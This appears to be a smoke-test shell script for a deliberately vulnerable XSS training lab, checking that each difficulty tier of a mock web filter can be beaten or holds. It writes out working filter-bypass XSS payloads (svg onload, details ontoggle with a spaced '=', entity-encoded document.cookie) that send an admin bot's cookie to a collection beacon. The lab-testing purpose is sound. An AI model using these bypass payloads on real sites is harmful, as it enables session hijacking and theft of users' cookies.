# Smoke test for lab 09 — Filter-Bypass XSS. Sourced by labs/smoke-test.sh.
#
# The sink is a reflected /s?q=… results page guarded by the "Sentinel WAF". The whole
# lab is about DEFEATING THE FILTER: each tier reflects raw HTML, so you just need a
# payload whose encoding slips past that tier's blacklist. Hand the crafted /s?q=… link
# to the admin bot via POST /api/report (it opens the link in a real DOM carrying the
# flag cookie), then read the value its browser beacons back from /api/collected.
# low/medium/high must capture the injected flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker/sibling payload at a stronger tier must be BLOCKED by the WAF.
#   medium: the low <svg onload> is blocked (<svg + on...= both matched).
#   high:   the medium payload leaks document.cookie in the clear → high's content rule blocks it.
SMOKE_NEG="medium high"

# The exfil primitive (jsdom has no fetch and won't fire <img onerror>, but auto-firing
# handlers like <svg onload>/<details ontoggle> DO run, and XHR works): steal
# document.cookie to the /collect beacon.  JS = low/medium payload body (keywords in the
# clear); JS_HI = high payload body with document/cookie HTML-entity-encoded in the value
# (docum&#101;nt.cooki&#101;) so the WAF's content rule can't see them but the browser
# decodes them back at render time.
JS="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(document.cookie));x.send()"
JS_HI="var x=new XMLHttpRequest();x.open('GET','/collect?c='+encodeURIComponent(docum&#101;nt.cooki&#101;));x.send()"

# URL-encode a whole payload for the query string.
urlenc() { node -e 'process.stdout.write(encodeURIComponent(process.argv[1]))' "$1"; }

# Send a crafted /s?q=<payload> link to the admin bot, then return any leaked FLAG.
_xss_try() { # base_url encoded_query
  local B="$1" q="$2"
  curl -s -o /dev/null -X POST "$B/api/report" \
    -H 'content-type: application/json' --data "{\"url\":\"/s?q=${q}\"}"
  curl -s "$B/api/collected" | grep -oE 'FLAG\{[^}]+\}' | head -1
}

smoke_solve() { # base_url level
  local B="$1" level="$2" p
  case "$level" in
    # low: WAF only blocks <script> → use another tag/handler.
    low)             p="<svg onload=\"${JS}\"></svg>" ;;
    # medium: <svg>/<img> and on\w+= blocked → put a space before "=" (regex misses it).
    medium)          p="<details open ontoggle =\"${JS}\"></details>" ;;
    # high: keep the space-before-= handler AND entity-encode document/cookie in the value
    #       so the content rule can't see them; the browser decodes them at render.
    high|impossible) p="<details open ontoggle =\"${JS_HI}\"></details>" ;;
  esac
  _xss_try "$B" "$(urlenc "$p")"
}

smoke_block() { # base_url level  — payload that MUST be blocked at this tier
  local B="$1" level="$2" p
  case "$level" in
    medium) p="<svg onload=\"${JS}\"></svg>" ;;                 # <svg + onload= → blocked
    high)   p="<details open ontoggle =\"${JS}\"></details>" ;; # document.cookie in the clear → content rule blocks
  esac
  _xss_try "$B" "$(urlenc "$p")"
}
